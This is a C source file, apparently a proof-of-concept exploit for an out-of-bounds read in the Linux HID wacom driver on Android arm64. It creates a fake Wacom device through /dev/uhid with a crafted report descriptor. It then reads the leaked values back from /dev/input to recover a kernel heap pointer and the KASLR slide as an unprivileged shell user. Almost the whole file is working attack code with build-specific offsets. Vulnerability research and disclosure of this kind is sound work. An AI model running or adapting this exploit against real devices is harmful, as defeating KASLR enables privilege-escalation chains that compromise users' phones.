/*
 * SPDX-License-Identifier: MIT
 * Copyright (C) 2026 woshigenm <woshigenm@gmail.com>
 */

/*
 * CVE-2026-98499 - HID/wacom: OOB read in wacom_wac_pen_serial_enforce()
 *
 * Target : Android 16, arm64 (vendor kernel based on Linux 6.12.58)
 * Kernel : Linux 6.12.58 vendor kernel
 * SELinux: Enforcing; runs as shell (uid 2000), no root
 * Patches: absent (upstream 9aa237cf6649, stable eaa7d29341ef)
 * Status : POC(info leak) - leaks KASLR slide and uhid_device heap base
 *
 * Boundary: this PoC demonstrates the OOB read primitive only. It does not
 * write, does not escalate privileges, and does not make the device panic.
 *
 * Mechanism: a crafted report descriptor declares a field with many usages
 * (maxusage) but Report Count 1.  wacom_wac_pen_serial_enforce() loops to
 * field->maxusage (pre-fix) and calls hid_field_extract() with
 * report_offset + j*report_size, reading past the received report inside
 * the uhid_device allocation.  HID_DG_TOOLSERIALNUMBER (0x0D005B) makes the
 * driver set WACOM_QUIRK_TOOLSERIAL and map MSC_SERIAL; the extracted value
 * is emitted to /dev/input/eventN and is readable by the shell user.
 *
 * Build: make
 * Run  : adb push build/poc /data/local/tmp/ && adb shell /data/local/tmp/poc
 */

#include <dirent.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <poll.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#define UHID_BUS_USB      0x03
#define WACOM_VID         0x056a
#define WACOM_PID_GENERIC 0x0001

/* usage index -> byte offset from raw_data+1:
 *   bit = 8 + index * 32 ; byte = bit / 8 ; addr = uhid + 87 + byte
 * 1096 -> uhid+4472 (waitq.head.next low 32)
 * 1097 -> uhid+4476 (waitq.head.next high 32)
 * 2288 -> uhid+9240 (worker.func low 32)
 * 2289 -> uhid+9244 (worker.func high 32)
 */
#define IDX_HEAP_LO 1096
#define IDX_HEAP_HI 1097
#define IDX_TEXT_LO 2288
#define IDX_TEXT_HI 2289

#define UHID_INPUT_NOFF 86 /* uhid_input2_req.data offset in uhid_device */

/* Link-time address of uhid_device_add_worker for the tested build.  The
 * slide is leak - LINKED; override for another vmlinux: -DLINKED_UHID_ADD_WORKER=0x... */
#ifndef LINKED_UHID_ADD_WORKER
#define LINKED_UHID_ADD_WORKER 0xffffffc080ea4a74ULL
#endif

#define MAX_EVENTS 64

static int build_rdesc(unsigned char *d, unsigned idx)
{
    unsigned max = 0x0100 + idx - 1;
    static const unsigned char t[] = {
        0x05, 0x0D,             /* Usage Page (Digitizer) */
        0x09, 0x02,             /* Usage (Pen) */
        0xA1, 0x01,             /* Collection (Application) */
        0x05, 0x0D, 0x09, 0x20, /* Digitizer / Stylus */
        0xA1, 0x00,             /* Collection (Physical) */
        0x85, 0x01,             /* Report ID 1 */
        0x05, 0x0D, 0x09, 0x32, /* InRange */
        0x15, 0x00, 0x25, 0x01, 0x75, 0x08, 0x95, 0x01, 0x81, 0x02,
        0x05, 0x0D,
        0x1A, 0x00, 0x01,       /* Usage Minimum 0x0100 (2-byte item) */
        0x2A, 0x00, 0x00,       /* Usage Maximum, patched below */
        0x09, 0x5B,             /* Usage 0x005B = Tool Serial Number */
        0x15, 0x00, 0x27, 0xFF, 0xFF, 0xFF, 0x7F,
        0x75, 0x20, 0x95, 0x01, 0x81, 0x02,
        0xC0, 0xC0
    };
    unsigned char *p;

    memcpy(d, t, sizeof(t));
    /* The 0x2A item (plus its two data bytes) starts 20 bytes before the end. */
    p = d + sizeof(t) - 20;
    p[0] = 0x2A;
    p[1] = max & 0xFF;
    p[2] = (max >> 8) & 0xFF;
    return sizeof(t);
}

static int uhid_create(const unsigned char *rdesc, int n)
{
    struct uhid_event ev;
    int fd;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, "cve-2026-98499",
            sizeof(ev.u.create2.name) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, n);
    ev.u.create2.rd_size = n;
    ev.u.create2.bus = UHID_BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = WACOM_PID_GENERIC;

    fd = open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0)
        return -1;
    if (write(fd, &ev, sizeof(ev)) != (ssize_t)sizeof(ev)) {
        close(fd);
        return -1;
    }
    return fd;
}

/* Service pending uhid events; returns 1 once UHID_START was seen. */
static int uhid_service(int fd)
{
    struct uhid_event r, w;
    int started = 0;

    while (read(fd, &r, sizeof(r)) == (ssize_t)sizeof(r)) {
        if (r.type == UHID_START) {
            started = 1;
        } else if (r.type == UHID_GET_REPORT) {
            memset(&w, 0, sizeof(w));
            w.type = UHID_GET_REPORT_REPLY;
            w.u.get_report_reply.id = r.u.get_report.id;
            w.u.get_report_reply.err = 0;
            w.u.get_report_reply.size = 0;
            (void)write(fd, &w, sizeof(w));
        } else if (r.type == UHID_SET_REPORT) {
            memset(&w, 0, sizeof(w));
            w.type = UHID_SET_REPORT_REPLY;
            w.u.set_report_reply.id = r.u.set_report.id;
            w.u.set_report_reply.err = 0;
            (void)write(fd, &w, sizeof(w));
        }
    }
    return started;
}

static int scan_events(int *fds, int max)
{
    DIR *d;
    struct dirent *e;
    int dfd, n = 0;

    d = opendir("/dev/input");
    if (!d)
        return 0;
    dfd = dirfd(d);
    while ((e = readdir(d)) != NULL && n < max) {
        int fd;

        if (strncmp(e->d_name, "event", 5) != 0)
            continue;
        fd = openat(dfd, e->d_name, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (fd < 0)
            continue; /* EACCES on some nodes: skip, do not abort */
        fds[n++] = fd;
    }
    closedir(d);
    return n;
}

static int send_input(int fd)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = 6;
    ev.u.input2.data[0] = 0x01; /* Report ID 1 */
    ev.u.input2.data[1] = 0x01; /* InRange = 1 */
    return write(fd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev);
}

static uint32_t collect_serial(int *fds, int n, int ms)
{
    struct pollfd pfd[MAX_EVENTS];
    int i;

    for (i = 0; i < n; i++) {
        pfd[i].fd = fds[i];
        pfd[i].events = POLLIN;
        pfd[i].revents = 0;
    }
    if (poll(pfd, n, ms) <= 0)
        return 0;
    for (i = 0; i < n; i++) {
        struct input_event ev;

        if (!(pfd[i].revents & POLLIN))
            continue;
        while (read(fds[i], &ev, sizeof(ev)) == (ssize_t)sizeof(ev)) {
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL && ev.value != 0)
                return (uint32_t)ev.value;
        }
    }
    return 0;
}

static uint32_t leak_one(unsigned idx)
{
    unsigned char rd[96];
    int rn = build_rdesc(rd, idx);
    int ufd, efd[MAX_EVENTS], en, i;
    uint32_t val = 0;

    ufd = uhid_create(rd, rn);
    if (ufd < 0) {
        perror("uhid_create");
        return 0;
    }
    for (i = 0; i < 50 && !uhid_service(ufd); i++)
        usleep(20000);
    usleep(150000); /* let hidinput_connect publish /dev/input/eventN */

    en = scan_events(efd, MAX_EVENTS);
    for (i = 0; i < 12 && val == 0; i++) {
        if (!send_input(ufd))
            break;
        uhid_service(ufd);
        val = collect_serial(efd, en, 30);
    }

    {
        struct uhid_event ev;

        memset(&ev, 0, sizeof(ev));
        ev.type = UHID_DESTROY;
        (void)write(ufd, &ev, sizeof(ev));
    }
    close(ufd);
    for (i = 0; i < en; i++)
        close(efd[i]);
    return val;
}

static int check_ptr(uint64_t v)
{
    return v != 0 && (v >> 48) == 0xffff;
}

int main(int argc, char **argv)
{
    uint32_t hlo, hhi, tlo, thi;
    uint64_t heap, text, slide;
    int ok_heap, ok_text, ok_slide;

    if (access("/dev/uhid", W_OK) != 0) {
        fprintf(stderr, "[-] /dev/uhid is not writable for uid %d\n", getuid());
        return 1;
    }

    hlo = leak_one(IDX_HEAP_LO);
    hhi = leak_one(IDX_HEAP_HI);
    tlo = leak_one(IDX_TEXT_LO);
    thi = leak_one(IDX_TEXT_HI);

    heap = ((uint64_t)hhi << 32) | hlo;
    text = ((uint64_t)thi << 32) | tlo;
    slide = text - LINKED_UHID_ADD_WORKER;
    ok_heap = check_ptr(heap);
    ok_text = check_ptr(text);
    ok_slide = ok_text && (slide % 0x200000ULL) == 0;

    printf("waitq.next  = 0x%016llx  [%s]\n", (unsigned long long)heap,
           ok_heap ? "OK: kernel heap pointer" : "WARN: not a kernel pointer");
    printf("uhid_device = 0x%016llx  [%s]\n",
           (unsigned long long)(heap - 0x1178),
           ok_heap ? "OK: page-aligned" : "WARN: invalid base");
    printf("worker.func = 0x%016llx  [%s]\n", (unsigned long long)text,
           ok_text ? "OK: kernel text pointer" : "WARN: not kernel text");
    printf("slide       = 0x%016llx  [%s]\n", (unsigned long long)slide,
           ok_slide ? "OK: 2MB aligned" : "WARN: not 2MB aligned");

    if (!ok_heap || !ok_text || !ok_slide) {
        fprintf(stderr,
                "[-] leak incomplete: check that the descriptor carries a\n"
                "    HID_DG_PEN application, a Stylus physical collection and\n"
                "    2-byte (0x1A/0x2A) Usage Minimum/Maximum items, and that\n"
                "    the wacom driver bound to the uhid device.\n");
        return 1;
    }
    return EXIT_SUCCESS;
}
